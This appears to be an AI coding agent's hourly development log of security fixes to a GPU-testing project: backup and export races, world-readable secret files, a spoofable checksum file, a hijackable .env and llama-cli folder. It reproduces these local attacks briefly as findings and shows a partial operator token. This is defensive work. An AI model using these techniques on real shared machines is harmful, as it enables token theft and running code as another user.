- I broke the new code 16 ways on purpose (old import back, plain write in the helper, wrong message, each of the six with no early check, plain writes in four tools, write errors swallowed or not turned into exit 2, compare's fixed temporary name back): **16 of 16 caught.**
- Lint (ruff): the new test file and the helper are clean; the six tools show the same old notes as before.
- **Full suite: 3,827 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree). Before this change: 3,787.

**Honest limits:** same as last hour. This stops slips and races on one machine, not someone who can already write to the folder. On a FAT-formatted USB stick the tool falls back to "create only if the name is free", where a power cut mid-write can leave a short file. These are check results anyone can re-make in seconds, so the real risk was always the *other* file the name pointed at. Nothing ran on a GPU.

**What you learned**
1. **A fix is only finished when you've looked for its siblings.** Last hour fixed one tool. The same plain "write to this name" sat in five more, and two of them were worse than the one fixed first.
2. **The danger of a careless save is to the file that was already there, not the new one.** A lost check result costs seconds. A replaced ledger costs everything.
3. **Know where your code runs.** The same Python file runs on your machine (all packages installed) and on GitHub's machine for the live check (none installed). A helper that's fine in one place can crash in the other, so there's now a test for that.
4. **Do the cheap checks before the slow work.** Checking the file name takes microseconds. The live site check makes dozens of network requests. Now a typo is caught first.

## 2026-12-05 (UTC): two backups at once no longer break each other (0.5.131)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last two hours fixed tools that saved a file under a name you gave them. I asked the same question of the one tool whose file matters most after the ledger itself: `python -m app.backup make`.

**Found (on 0.5.130, real processes).** A 119 MB ledger, two `backup make` runs to the same `--out` started a moment apart (a scheduled backup and one you type by hand during an incident, say), six rounds:

```
round 1: A exit 2 | B exit 2 | file on disk: none      (both: "backup failed: disk I/O error")
round 2: A exit 2 | B exit 2 | file on disk: none
round 3: A exit 0 | B exit 1 | B: Traceback ... FileNotFoundError
round 4: A exit 0 | B exit 1 | B: Traceback ... FileNotFoundError
round 5: A exit 0 | B exit 1 | B: Traceback ... FileNotFoundError
round 6: A exit 0 | B exit 2 | B: "already exists; pick a new file name"   (no overlap)
file saved at the name mid-backup: make exit 0, file now: "SQLite format 3"  (replaced)
```

In plain words:
- **Every backup worked under the same scratch name**, `<out>.partial`, and deleted whatever was there before starting. So the second run deleted the first run's half-made copy, and the first then wrote into a file that no longer had a name. When the timing was just wrong, **both failed and you had no backup at all**.
- **The finished backup was moved into place with "replace"**, so a file someone saved at that name in the meantime was silently overwritten.

**Shipped (`backup-make-v2`)**
- **A scratch name of its own for every run**: `.<out>.<random>.partial`, owner-only from the first byte.
- **Locked while the run lives** (`flock`). It's created and locked under a different name first and only then renamed, so no other run ever sees it unlocked.
- **The finished backup never replaces anything.** It gets its name through the same helper as the last two hours (`app/out_file.py`, a hard link). If a file appeared there meanwhile, it's kept and you get one line, exit 2. On a FAT USB stick (no hard links) it's an owner-only exclusive copy instead.
- **Leftovers from a killed run** (`kill -9`, a power cut) still get cleaned up by the next backup to the same name. Now it only removes a scratch file **nobody holds the lock on**, so a backup that's still running is never touched. Before, the cleanup is exactly what killed live backups.
- **The scratch file is removed on every failure**, including a snapshot that fails its own check. It holds every hidden-test answer.

**Proof**
- The same six rounds after the fix: every round **one backup** (exit 0, the printed sha256 matches the file on disk, `backup check` passes) **and one plain refusal** (exit 2, no traceback). The file saved mid-backup is still `keep me`. `kill -9` mid-backup, then the same command again: leftovers gone, backup made.
- 12 tests in `tests/test_backup_make.py`: two real processes at once (3 rounds), a real `kill -9`, a live run's lock, look-alike names left alone, the FAT fallback, a failed check leaving nothing. **8 fail on the old code.** The other 4 check things that must stay true (a dangling link refused before copying, the FAT copy is owner-only, the report tools keep 0644 and their wording).
- I broke the new code 14 ways on purpose (one fixed scratch name, `os.replace` back, cleanup ignoring the lock, no cleanup, no lock, public mode on the fallback, any name counted as a leftover, scratch file kept, a refusal turned into a traceback, `exists` instead of `lexists`, side files left, fallback overwriting, wrong wording, no "same file?" check): **13 of 14 caught**. One ("scratch file kept") was missed at first, so I added the "failed check leaves nothing" test. The 14th (the "same file?" check between finding a leftover and locking it) changes nothing without a deliberate race.
- Lint (ruff): the new test file and `out_file.py` are clean; `backup.py` shows the same one old note as before.
- **Full suite: 3,839 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,827. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,840 passed, 1 skipped** (the root-only test).

**Honest limits:** the lock is advisory `flock`, same machine only. On Windows there's no lock, so no leftover cleanup. On a network drive it isn't reliable. A scratch file left by a version before 0.5.131 (`<out>.partial`, no dot in front) isn't removed: delete it by hand. Nothing ran on a GPU.

**What you learned**
1. **"Clean up before you start" is dangerous when two copies can run.** The old cleanup was meant for leftovers from a crash. It couldn't tell a crash's leftovers from a live run's work, so it destroyed the live one.
2. **A lock tells you who's still alive.** When a program is killed, the operating system drops its lock. So "can I lock this file?" is a reliable way to ask "is its owner gone?", and only then is it safe to delete.
3. **Give every run its own scratch space.** Two runs sharing one temporary name is the root of three bugs fixed in the last week (key rotation, `compare`, and now backups).
4. **The worst failure is the quiet one.** "Both backups failed" at least printed an error. "Your file was replaced, exit 0" printed nothing, and you'd only find out when you needed that file.

## 2026-12-05 (UTC): the ledger copy's working file is private, and never left lying around (0.5.132)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. Last hour fixed how `backup make` builds its file under a temporary name. I asked the same question of the only other tool that does that: `python -m app.ledger_copy export`, which makes the redacted copy of the ledger that strangers will download. It turned out to matter more there, because until redaction is finished, that temporary file **is the whole, unredacted ledger**.

**Found (on 0.5.131, real processes, a ledger with a hidden test whose answer is `SECRET-EXPECTED-...`):**

```
during an export:  -rw-r--r--  copy.sqlite3.partial   (live ledger: -rw-------)
                   SECRET-PROMPT 1 / SECRET-EXPECTED 1 / SECRET-ANSWER 1 found in it
after kill -9:     -rw-r--r--  copy.sqlite3.partial   still there
git check-ignore prototype/ledger-copy.sqlite3.partial -> NOT ignored
two exports to one name, A paused, B runs:  A exit 1 Traceback | B exit 0
two exports to one name, both paused:       A exit 1 Traceback | B exit 1 Traceback | no copy
file saved at the name mid-export:          exit 0, "keep me" replaced by the copy
--out in a folder that doesn't exist:       Traceback (sqlite3.OperationalError)
```

In plain words:
- **For a few seconds every export put a full copy of the ledger where any user on the machine could read it.** The ledger itself has been owner-only since 0.5.59, but SQLite makes new files readable by everyone unless told otherwise, and the export never told it.
- **If the export was killed in those seconds, that file stayed.** It sat next to where the redacted copy goes, and git didn't ignore its name. Following the README's own example (export inside `prototype/`), one routine `git add -A` would have published every hidden-test answer to the public repo, which Netlify serves.
- **Two exports to the same name broke each other**, exactly like last hour's backups (same shared temporary name, same "clean up first").
- **A file saved at the name meanwhile was silently replaced.**

**Shipped (`copy-export-v2`)**
- **The name is checked first**: it must not exist in any form (a link to nothing counts) and its folder must exist. One line, exit 2: "... already exists; pick a new file name. Nothing was written or recorded."
- **A private, locked working file for every run**: `.<out>.<random>.partial`, owner-only from the first byte (SQLite gives its `-journal` the same mode, and I checked that the journal holds the secrets too before the commit). Last hour's helpers moved into `app/scratch_file.py`, so backups and copies now share one implementation instead of two copies of it.
- **Readable by others only once it's safe**: the file switches to `0644` (it's meant to be published) only after redaction and both checks passed.
- **Never replaces a file**: the finished copy gets its name with a hard link (same `out_file.place` as the last three hours), and only then is the export recorded in the ledger. If a file appeared meanwhile, it's kept and nothing is recorded.
- **Leftovers of a killed run** are removed by the next export to the same name, but only if no running export holds their lock. The old `<out>.partial` name is still removed too, as before.
- **Safety net in `.gitignore`**: every working-file name (`*.partial` plus its `-journal`/`-wal`/`-shm`, `.*.staging`) is now ignored everywhere in the repo, for all tools that make them.

**Proof**
- The same runs after the fix: the working file is `-rw-------` during the export and after `kill -9`; the next export removes it and succeeds. Both race orders: one copy (exit 0) and one plain refusal (exit 2), no traceback. Ten more rounds of two real processes started together: always one `0`, one `2`, one file, no traceback. The file saved mid-export is still `keep me`. The link to nothing and the missing folder are one-line refusals.
- 20 tests in `tests/test_copy_export.py`. **17 fail on the old code.** The other 3 check things that must stay true (an old-style leftover is still removed, a scratch name under `data/` was already ignored, and the copy itself must stay committable for `reports/`).
- I broke the new code 14 ways on purpose (no switch to 0644, 0644 from the start, a replacing rename, no cleanup, cleanup ignoring the lock, `exists` instead of `lexists`, no folder check, database or placing errors left as tracebacks, no old-name cleanup, side files kept, no lock taken, working file made public, recording before placing): **14 of 14 caught.**
- Lint (ruff): the new files are clean; `ledger_copy.py` and `backup.py` show the same one old note each as before.
- **Full suite on the working tree: 3,859 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,839. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,860 passed, 1 skipped** (the root-only test).

**Honest limits:** the lock is advisory `flock`, same machine only; on Windows a killed run's leftover isn't cleaned up. Someone who is already logged in as you can read the ledger anyway; this closes the gap for *other* users on the machine and for leftovers reaching git. A copy exported under a strict umask used to stay owner-only and is now always `0644`, on purpose (it's redacted and made for sharing). No real copy has been published yet. Nothing ran on a GPU.

**What you learned**
1. **A file's permissions are decided when it's created.** Making a file private *after* writing secrets into it is too late: anyone who opened it in between keeps their open handle. That's why the working file is created owner-only before a single byte goes in, and only made public once the secrets are gone.
2. **"Redacted at the end" means "unredacted until the end".** The finished copy was always clean. The danger was the minutes before, and what happens if the program dies in them.
3. **`.gitignore` is a seatbelt, not the brakes.** The real fix is not leaving the file behind (the next run cleans it up). Ignoring the names in git is the second layer, for the time between a crash and the next run.
4. **Shared code beats copied code.** Last hour's fix lived inside `backup.py`. Instead of pasting it into a second tool, it's now one module both use, so the next fix to it fixes both.

## 2026-12-06 (UTC): the rig tools never lose a recording to a bad file name (0.5.133)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last four hours made every tool that *publishes* a file (reports, backups, ledger copies, the checkers) check its `--out` name first and write it safely. I asked which tools that save a file were still left out. The answer: the six you'll actually run **on the rig** in Phase 3, which matters because their results come from runs that take minutes and can't be repeated exactly.

**Found (on 0.5.132, real runs with a 3-second fake "GPU test" on a fake amdgpu sysfs):**

```
gpu_run, --out in a missing folder (3 s test)      -> FileNotFoundError traceback | 3.1 s | report lost
gpu_run, --out is a link to nothing (3 s test)     -> 2 "refusing to overwrite"   | 3.0 s | report lost
gpu_sensors --samples 6, missing folder            -> FileNotFoundError traceback | 2.5 s | readings lost
gpu_sensors, --out is a link to nothing            -> 2 "refusing to overwrite"   | 2.5 s | readings lost
hw_inventory, --out in a missing folder            -> FileNotFoundError traceback (after reading the rig)
```

In plain words:
- **A typo in the folder name cost you the whole run.** The tools only checked "is there already a file here?" before starting, never "does the folder exist?". On the rig, `gpu_run` can record for up to 6 hours. `phase3_check` and the two-worker `rehearsal` had the same gap (the rehearsal would enroll two workers on the coordinator and run 28 checks first).
- **A link pointing at nothing slipped past the check.** Python's `os.path.exists` says "no" for a dangling link, so the test ran and the tool refused only at the end.
- **A file saved at the name during the run** made the tool refuse at the end and throw the report away; **a full disk** left a half-written file under the real name, which then blocked the next try.

**Shipped (`rig-out-v1`)**
- **Checked before anything runs**: `gpu_run`, `gpu_sensors`, `hw_inventory`, `phase3_check`, `rehearsal` and `repeat_check compare` now refuse a name that exists in any form (file, folder, link, link to nothing) or whose folder is missing, in one line, exit 2, ending "Nothing was run or written."
- **Written whole or not at all, never over or through anything**: all six now use the same `app/out_file.py` helper as the report, backup and checker tools (temporary name of its own, then a hard link that never replaces a name).
- **Never lost**: if saving still fails at the end (folder removed, disk full, a file appeared), the tool says why and **prints the report on screen** instead, so you can copy it. It's printed with plain ASCII only, because a report can contain a stranger's text (the tail of a command's output) and raw escape codes could mess with your terminal.
- `repeat_check compare` keeps its owner-only file mode; `repeat_check collect --out-dir` also refuses a dangling link and a missing parent before doing anything.

**Proof**
- The same runs after the fix: every bad name refused in 0.0 s, before the test started. A folder removed *during* the test: exit 2 and the full report on screen. A file saved meanwhile: kept as `keep me`, report on screen.
- 17 tests in `tests/test_rig_out.py`. **All 17 fail on the old code** (honestly: 2 of those only because the `save_or_show` helper is new, and 1 because a report saved under a strict umask is now readable by others on purpose).
- I broke the new code 15 ways on purpose (removed each of the six early checks, `exists` instead of `lexists`, no parent-folder check, fallback prints nothing, fallback prints raw text, `mode` ignored, `compare` report made public, "saved" claimed after a failure, the rehearsal's old writer put back, a half-written temp file left behind): **15 of 15 caught.**
- One older test expected a raw `FileExistsError` from `rehearsal.write_report`; it now expects the plain-language error.
- Lint (ruff): the new test file and `out_file.py` are clean; `gpu_sensors.py` and `hw_inventory.py` show the same 3 old notes as before. (Ruff also caught that a literal right-to-left character had slipped into my own test source, the very kind of hidden character the test is about; it's an escape now.)
- **Full suite: 3,876 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in the foreground in two halves. Before this change: 3,859. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,877 passed, 1 skipped** (the root-only test).

**Honest limits:** this guards against slips and races on one machine, not against someone who can already write to the folder. The on-screen fallback lives only in your terminal, so copy it before closing the window. Nothing ran on a GPU; the "GPU test" here is a fake sysfs tree.

**What you learned**
1. **Check the cheap things before the expensive thing.** Whether a folder exists costs a microsecond to check; a GPU recording costs minutes or hours. Any check that *can* run first *should* run first.
2. **"Does this file exist?" has a trick answer.** A link pointing at nothing "doesn't exist" to most checks, but you still can't create a file there. That's why the tools now ask "is *anything* at this name?" (`lexists`).
3. **When saving fails, show the result rather than throw it away.** A report on screen is clumsy, but it's infinitely better than "error, start over".
4. **Text from a program's output is a stranger's text.** Even your own rig's command output can contain escape codes; printing it as plain ASCII keeps your terminal yours.

## 2026-12-06 (UTC): a release is written whole, and its checksum file is checked against the signatures (0.5.134)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last five hours moved every tool that saves a file onto one safe writer. One was still left out: `release make`, which writes the two files a rig owner will download first (`release.json` and `SHA256SUMS`). And while reading it I noticed the Stay Safe page's **step 1** (`sha256sum -c SHA256SUMS`) trusts a file nobody signs.

**Found (on 0.5.133, real runs on a 40-file git folder):**

```
--out release.json is a link to nothing   -> FileExistsError traceback (exit 1)
SHA256SUMS is a link to nothing           -> traceback after release.json was written; retry: "already exists"
write cut short (4 KB file size limit)    -> OSError traceback; truncated release.json left; retry refused
mod1.py swapped + SHA256SUMS rewritten    -> sha256sum -c: all OK;  release verify (no --root): "OK", not a word
```

In plain words:
- **`make` could leave half a release behind**, and then refuse to try again because "it already exists". It only asked "is there a file here?" (which says no for a link pointing nowhere), and wrote straight under the real names.
- **Step 1 on the Stay Safe page can be fooled.** Anyone handing out a doctored download can swap a file *and* rewrite `SHA256SUMS` to match; `sha256sum -c` then says OK. Step 2 (`release verify --root`) did still catch the swapped file, but it never said "this SHA256SUMS isn't the one the signers approved", and without `--root` it said plain OK.

**Shipped (`release-files-v1`)**
- **Names checked first**: `release.json`, `SHA256SUMS` and `release.sigs.json` must not exist in any form (links to nothing included), `--out` can't be called `SHA256SUMS` or sit inside a file. One line, exit 2, "Nothing was hashed or written." A missing folder is still created (the README's own example relies on that).
- **Both files whole, or neither**: each is written in full under a temporary name of its own, then linked into place without ever replacing a name (`app/out_file.py`, the same helper as the last five passes). If `SHA256SUMS` can't be placed, the `release.json` this run just placed is taken back (only if it is still the same file), so the retry works.
- **The signature file** is written the same way (before, later signatures went through one shared `release.sigs.json.tmp` name that followed a link planted there).
- **`release verify` now checks `SHA256SUMS`** (next to the manifest, or `--sums`): it must be byte for byte the list made from the signed manifest. Otherwise it fails and says how ("1 listed with another hash (mod1.py)", files left out, extra files, odd lines). It never follows a link, never waits on a pipe and never reads more than it needs. A missing `SHA256SUMS` is only a note.
- **Stay Safe page**: one added sentence under the two steps: "Step 2 also checks that your SHA256SUMS is the list the signers approved, so a copy rewritten to match a swapped file is caught." No other wording changed; checked at 390 px (no sideways scroll), site and accessibility checkers pass.

**Proof**
- The same runs after the fix: one-line refusals with nothing written; "File too large. The release was not written" with an empty folder, and the retry works; the doctored download gives `FAIL  SHA256SUMS ... is not the signed list of files: 1 listed with another hash (mod1.py)` and `NOT OK`.
- 26 tests in `tests/test_release_files.py`. **25 fail on the old code**; the 26th checks something that must stay true (a missing folder is still made).
- I broke the new code 16 ways on purpose (name check back to `exists`, each refusal removed, hashing before checking, no take-back, take-back ignoring which file it is, the old direct write, the old shared temp name, `verify` ignoring the result, following links, blocking on a pipe, reading a huge file whole, failing on a missing file, swallowing a write error, raw names): **15 of 16 caught.** The 16th (names in the mismatch message not cleaned) changes nothing visible, because the report printer cleans every line again.
- Lint (ruff): the new test file is clean; `release.py` shows the same 2 old notes as before.
- **Full suite on the working tree: 3,902 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in two halves. Before this change: 3,876. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,903 passed, 1 skipped** (the root-only test).

**Honest limits:** a `kill -9` in the instant between placing the two files can leave `release.json` alone (`verify` then notes the missing `SHA256SUMS`). `verify` can say the checksum file isn't the signed one, not who changed it. No real release has been made or signed yet (no signers chosen). Nothing ran on a GPU.

**What you learned**
1. **A checksum file only proves something if you trust where it came from.** `SHA256SUMS` says "these files have these fingerprints", but whoever hands you the files can hand you a matching list too. The *signatures* are what tie the list to real people; now the signed check also vouches for the plain list.
2. **Two files that belong together should appear together.** Writing one, then the other, leaves a window where only half exists. Preparing both first and only then putting them in place shrinks that window to almost nothing, and if the second one fails, the first is taken back.
3. **Clean up only what is provably yours.** Before deleting the half-release, the tool checks it's still the very file it created (same "inode", the file's ID number on disk), so it can never delete something another program put there.
4. **A step that can't fail is a step that can't warn.** Step 1 on the Stay Safe page could only ever say OK about a doctored list. Making step 2 look at step 1's input means the two checks now back each other up.

## 2026-12-06 (UTC): a file a tool says it saved survives a power cut (0.5.135)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The last six hours made every tool that writes a *new* file write it whole. I asked the next question: when a tool *replaces* a file, or makes a key file it will keep, is the result still there if the power goes a few seconds after it says "done"?

**Found (on 0.5.134, with a recorder of every name change and flush the code asked the system for):**

```
key_rotation rotate          history + new key swapped in, folder never flushed  -> the rotated-away key can come back
secret_file (worker key, pinned coordinator key, first signing key)  folder never flushed -> a new key file can vanish
model_registry pin / download, challenge_pool, meme_gallery add, 2nd release sign  -> same: old file back, or no file
publish_report add           0 of 3 files flushed, index never flushed            -> index can name a period with empty files
ledger (SQLite, WAL)         sync level left to the SQLite build (NORMAL on some) -> last "accepted" results can be lost
```

In plain words:
- **Saving a file takes two flushes, and most tools did one.** They pushed the file's *contents* to the disk, but not the *folder*, which is where the file's name lives. Until the folder is flushed, the computer may still be holding the change in memory. A power cut then brings back the old file, or no file.
- **The worst case is key rotation.** You rotate the coordinator key because the old one may be exposed; a power cut a few seconds later could quietly bring the old key back.
- **Publishing a report period flushed nothing at all**, so after a power cut the public index could point at files that were still empty, which the checker (and CI) would refuse.

**Shipped (`durable-v1`)**
- New `app/durable.py` (standard library only): `replace` swaps a file in and then flushes its folder; `flush_folder` and `flush_file` for the other cases.
- **Key rotation** flushes the handover history *before* swapping in the new key, then flushes the swap, so the disk never holds the new key without the record that vouches for it. The "finish a half-done rotation" path flushes too.
- **Secret files** (worker keys, the pinned coordinator key, the first signing key): new and replaced key files flush their folder.
- **Model pin, finished model download, challenge pool, gallery, later release signatures**: same.
- **`publish_report add`**: the three period files, the period's folder and then the reports folder are flushed before the index changes; the index itself is flushed and swapped in.
- **The ledger** asks SQLite for `synchronous=FULL` on every connection that can write, so each commit is on disk before the reply says "accepted". This machine's SQLite already defaulted to FULL, so nothing gets slower here; the setting protects builds that default lower.
- `out_file` now uses the same helper (one rule for every tool). A guard test that keeps `out_file` free of installed packages (the live site check runs on GitHub with nothing installed) now also checks `durable.py`.

**Proof**
- 16 tests in `tests/test_durable.py`. **12 fail on the old code**; the other 4 check the new helper itself.
- I broke the new code 20 ways on purpose (each flush removed in turn, the history flushed after the key swap instead of before, flush errors no longer swallowed, the sync setting dropped, `out_file`'s flush removed): **20 of 20 caught.**
- Lint (ruff): the two new files are clean; the nine changed files show the same 16 old notes as before.
- **Full suite on the working tree: 3,918 passed, 2 skipped** (the root-only test, and the release check that needs a clean tree), run in two halves. Before this change: 3,902. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,919 passed, 1 skipped** (the root-only test).

**Honest limits:** a flush is a request. A disk or USB stick that lies about having written (cheap drives with write caches do) can still lose data. Some file systems can't flush a folder at all; then the file is saved but not guaranteed, and that is not reported as an error (the same rule `out_file` already had). I did not cut any power: the tests prove the code *asks* the disk to keep what it said it saved, in the right order. Nothing ran on a GPU.

**What you learned**
1. **"Saved" means two things reached the disk: the contents and the name.** The name lives in the folder, so the folder needs its own flush. Most tools only did the first half.
2. **Computers lie a little for speed.** When a program writes, the system usually keeps the change in memory and writes it out a few seconds later. `fsync` is how a program says "don't come back until it's really on the disk".
3. **Order matters when two files belong together.** The key's handover record must be safe on disk *before* the new key replaces the old one, or a crash could leave a key with no paper trail.
4. **Defaults can differ between machines.** SQLite's safety level is a build choice. Asking for it explicitly means the coordinator behaves the same on your box as on this one.

## 2026-12-06 (UTC): a settings file other people on the machine can read or change stops the start (0.5.136)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. The eighth pass (0.5.59) made the ledger and the key files private to their owner. I asked what that pass left out: the file that holds the **operator token** itself, `prototype/.env`.

**Found (on 0.5.135, real runs with a second account, `nobody`, on the same machine):**

```
(1) Quick start as written (cp + echo >> .env)  .env is 0644 -> coordinator starts, no warning
    as nobody: grep OPERATOR_TOKEN .env         -> OPERATOR_TOKEN=RhVLTjxGLBz_8cn...   (the whole token)
(2) .env 0666, nobody edits four lines           -> starts; tiebreak False | audit rates 0.0 0.0 0.0
(3) no .env in prototype/, nobody writes one in a shared folder above the clone
                                                 -> loaded /srv/bnh-demo/shared/.env; tiebreak False | audit rates 0.0 0.0 0.0
(4) .env is a named pipe                         -> the name check waits forever
```

In plain words:
- **The Quick start left the token readable by everyone on the machine.** Files are made "readable by all" by default on Linux. Anyone with an account on that box could copy the operator token, which unlocks every operator action (hidden tests and their answers, enrollment codes, the pause button).
- **A `.env` others can change is a remote control for your protections.** Four edited lines switched off re-checks and tie-breakers, and the coordinator started happily.
- **python-dotenv looks upward.** If there's no `.env` next to the code, it tries the folder above, then the one above that, all the way to `/`. A stranger's `.env` in a shared folder up the chain became your settings. On a rig, the same trick could set `BNH_COORDINATOR_KEY` to a stranger's key.

**Shipped (`env-file-v1`)**
- New `app/env_file.py`, run inside the `.env` check the coordinator and the worker already do when they start (`settings-names-v1`). The start is refused, listing every problem and its fix, when `.env`:
  - **belongs to another account** ("if you didn't put it there, delete it"); root-owned is fine;
  - **can be changed by others**, or others can add or swap files in its folder (`chmod 600` / `chmod go-w`); a sticky folder like `/tmp` is fine, and for a link the real file's folder is checked too;
  - **holds a token or code others can read**: `OPERATOR_TOKEN`, `SUBMITTER_TOKEN`, `BNH_ENROLLMENT_CODE`, or an unknown name that looks secret. The fix says `chmod 600` *and* "make a new one", because others may already have it. Empty lines like `OPERATOR_TOKEN=` don't count;
  - isn't a plain file, or is over 1 MiB. It's opened once and never waits on a pipe.
- "Others" means other *people*: group permissions only count when someone besides you is in the group (Ubuntu gives everyone a private group, so a normal clone there is fine).
- **Quick start**: `cp .env.example .env` became `install -m 600 .env.example .env` (a copy only you can read). CI runs the Quick start word for word, and now also checks the file came out 0600.
- Messages name settings, never values.

**Proof**
- Same runs after: (1) and (2) stop with `holds OPERATOR_TOKEN and other users on this machine can read it; run: chmod 600 ..., then make a new OPERATOR_TOKEN` and `other users can change .env ... and so switch protections off`; at 0600 it starts. (3) stops with `belongs to another user (uid 65534)`, for the coordinator and the worker. (4) is refused at once.
- 32 tests in `tests/test_env_file.py`; **19 fail on the old code**, plus the Quick start run. One test runs only as root and replays (3) with the real `nobody` account and the real upward search.
- I broke the new code 19 ways on purpose (each rule switched off, read and write checks swapped, the sticky-folder exception dropped or widened, the link's folder skipped, opening the file in a way that waits on a pipe, counting empty values as secrets, putting values in messages, loosening the private-group test): **19 of 19 caught.**
- Lint (ruff): the new files are clean.
- **One failure on the way, and why:** the first full run had one red test in an unrelated file (`test_json_file.py`). The cause was mine: the worker loads `.env` into the environment *before* checking it, so my worker tests left `BNH_COORDINATOR_KEY` behind for later tests. Shown by running the two files together (fails) and fixed in the test setup, which now puts every setting back afterwards (passes). The worker itself behaves the same: it stops before using anything it loaded.
- **Full suite on the working tree: 3,950 passed, 2 skipped** (the same 2 skips as before), run in two halves. Before this change: 3,918. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,951 passed, 1 skipped**. **CI then failed one of my new tests** (`test_a_file_another_account_made_stops_the_coordinator`): GitHub runs the tests as an ordinary user, not root, so the test fakes "another account" by changing who the program thinks it is, and that made the *folder* look like someone else's too, giving two (correct) problems where the test expected one. Fixed the test to look for the right problem among all of them, re-ran the file as an ordinary account here (`nobody`: 31 passed, the root-only one skipped) and as root (32 passed). The checking code didn't change.

**Honest limits:** python-dotenv has already read the file when the check runs, so this stops the start; it doesn't un-read anything. Root, and anyone running as you, can still read everything. A file root owns is trusted. Windows only gets the plain-file check. If you already made a `.env` somewhere, see the new note in USER_TODO (`chmod 600`, and a new token if others had accounts there). Nothing ran on a GPU.

**What you learned**
1. **New files are readable by everyone on Linux unless you say otherwise.** The "umask" (usually 022) decides that. Secret files need `chmod 600` or a tool like `install -m 600` that makes them private from the first byte.
2. **A settings file is part of your security.** Whoever can edit it can turn your protections off, so "who can write this file" matters as much as "who can read it".
3. **Tools that search for files can find the wrong one.** python-dotenv walks up through parent folders; that's convenient, but it means a file you never made can be picked up. Checking who *owns* the file catches that.
4. **Tests can leak into each other.** One test changing the environment can break a totally different test later. When a test fails only in the full run, suspect shared state left behind, then prove it by running just the two files together.

## 2026-12-11 (UTC): the program and model file a rig runs can't be changed by other accounts (0.5.137)

**Why this, this hour.** The open PR (#5) has green CI and merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another "code audit" pass. Last hour's pass (0.5.136) asked who else on the machine can read or change `.env`. I asked the same question of the two files every AI job actually *runs*: the `llama-cli` program and the model file.

**Found (on 0.5.136, real runs with two accounts on this machine: `rigowner` runs the worker, `nobody` is the stranger; fake llama-cli, no GPU):**

```
(1) llama.cpp folder 0777, nobody replaces llama-cli   -> next AI job ran nobody's script AS rigowner
                                                          ran-as: uid=30033(rigowner); it listed rigowner's private folder
(2) model folder 0777, nobody swaps tiny.gguf just     -> result: "answer from model ec06faaab5da" (nobody's file)
    after the worker hashed it                            the pinned file is 8bbb76bc378b; no warning
```

In plain words:
- **(1) is the serious one.** A folder anyone can write is a folder anyone can put their own program in. The worker then started that program with all of the rig owner's rights: their worker key, their files, everything. People make folders world-writable by accident all the time (`chmod -R 777` to "fix" a permission error, or a shared `/opt` folder).
- **(2) is a "time of check, time of use" gap.** The worker checked the model's fingerprint, then llama-cli opened the file again by name a moment later. In between, a stranger who can write to the folder can switch files. An honest rig would then fail its re-checks and lose points, and a deliberately broken model file is how bugs in llama.cpp's file reader get reached.

**Shipped (`run-files-v1`)**
- New `app/run_files.py`. Before every AI job, and when the worker starts, the program and the model file must pass four rules: a regular file; owned by you or root; nobody else can change it; and **every folder from `/` down to it** (along the path as written *and* the real path behind any link) is yours or root's and closed to other accounts' writes. Sticky shared folders like `/tmp` are fine, because others can't move your file there.
- If anything fails, the job is refused **before llama-cli starts**, the rig stops offering AI jobs, and the worker prints a note at start saying exactly which `chmod go-w ...` fixes it.
- Same "other accounts" rule as last hour: group permissions only count when the group has someone besides you in it.

**Proof**
- Same runs after: both refused with `other users can add or swap files in /srv/llama.cpp/bin, above the llama-cli program; run: chmod go-w /srv/llama.cpp/bin` (and the same for the model folder); the stranger's script never ran (`/tmp/ran-as.txt` was never written). After running the suggested `chmod go-w`, the job ran and used the pinned model (`8bbb76bc378b`).
- 20 tests in `tests/test_run_files.py`; **11 fail on the old code** (the other 9 test the new rule on its own). They pass as root and as an ordinary account (the way GitHub runs them).
- I broke the new code 15 ways on purpose (sticky-folder exception dropped, only the nearest folder checked, link target skipped, link's own folder skipped, each owner and write check dropped, model never checked, checked only at start, checked only per job, no startup note, links not followed): **15 of 15 caught.** The first round caught 14; the miss (folder owner check) got its own test.
- Lint (ruff): the new files are clean; the changed files show the same one old note as before.
- **Full suite on the working tree: 3,970 passed, 2 skipped** (the same 2 skips as before), run in four parallel parts. Four timing tests in `test_child_stop.py` failed under that load and passed when re-run on their own (16 of 16); they test stop signals with short waits, and I didn't touch that code. Before this change: 3,950. After committing, the release check that needs a clean tree ran and passed too (`tests/test_release.py`, 54 of 54), so **on the committed tree: 3,971 passed, 1 skipped** (the root-only test).

